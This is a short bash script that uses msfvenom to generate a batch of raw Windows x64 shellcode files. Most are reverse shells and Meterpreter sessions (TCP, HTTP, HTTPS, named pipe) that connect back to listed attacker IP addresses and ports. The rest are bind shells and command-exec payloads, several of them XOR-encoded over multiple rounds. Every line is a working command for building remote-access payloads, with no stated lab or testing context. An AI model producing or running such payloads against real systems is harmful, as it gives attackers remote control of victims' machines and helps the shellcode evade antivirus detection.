#!/bin/bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.1.10 LPORT=4444 -f raw -o reverse_tcp_raw.bin
msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.10.5 LPORT=8443 -e x64/xor_dynamic -i 5 -f raw -o reverse_tcp_xor.bin
msfvenom -p windows/x64/shell_reverse_tcp LHOST=172.16.0.20 LPORT=1337 -e x64/xor -i 3 -f raw -o reverse_tcp_xor_plain.bin
msfvenom -p windows/x64/meterpreter/reverse_https LHOST=203.0.113.42 LPORT=443 -f raw -o meterpreter_reverse_https.bin
msfvenom -p windows/x64/meterpreter/reverse_http LHOST=198.51.100.7 LPORT=8080 -f raw -o meterpreter_reverse_http.bin
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.0.0.55 LPORT=5555 -e x64/xor_dynamic -i 7 -f raw -o meterpreter_reverse_tcp_encoded.bin
msfvenom -p windows/x64/meterpreter/reverse_named_pipe LHOST=10.10.20.1 LPORT=445 PIPENAME=msrpc -f raw -o meterpreter_named_pipe.bin
msfvenom -p windows/x64/shell_bind_tcp LPORT=9001 -f raw -o bind_tcp_raw.bin
msfvenom -p windows/x64/shell_bind_tcp LPORT=7777 -e x64/xor_dynamic -i 4 -f raw -o bind_tcp_encoded.bin
msfvenom -p windows/x64/meterpreter/bind_tcp LPORT=6666 -f raw -o meterpreter_bind_tcp.bin
msfvenom -p windows/x64/exec CMD=calc.exe -f raw -o exec_calc.bin
msfvenom -p windows/x64/exec CMD=cmd.exe -e x64/xor -i 2 -e x64/xor_dynamic -i 3 -f raw -o exec_double_encoded.bin
msfvenom -p windows/x64/messagebox TEXT="pwned" TITLE="test" -f raw -o messagebox.bin
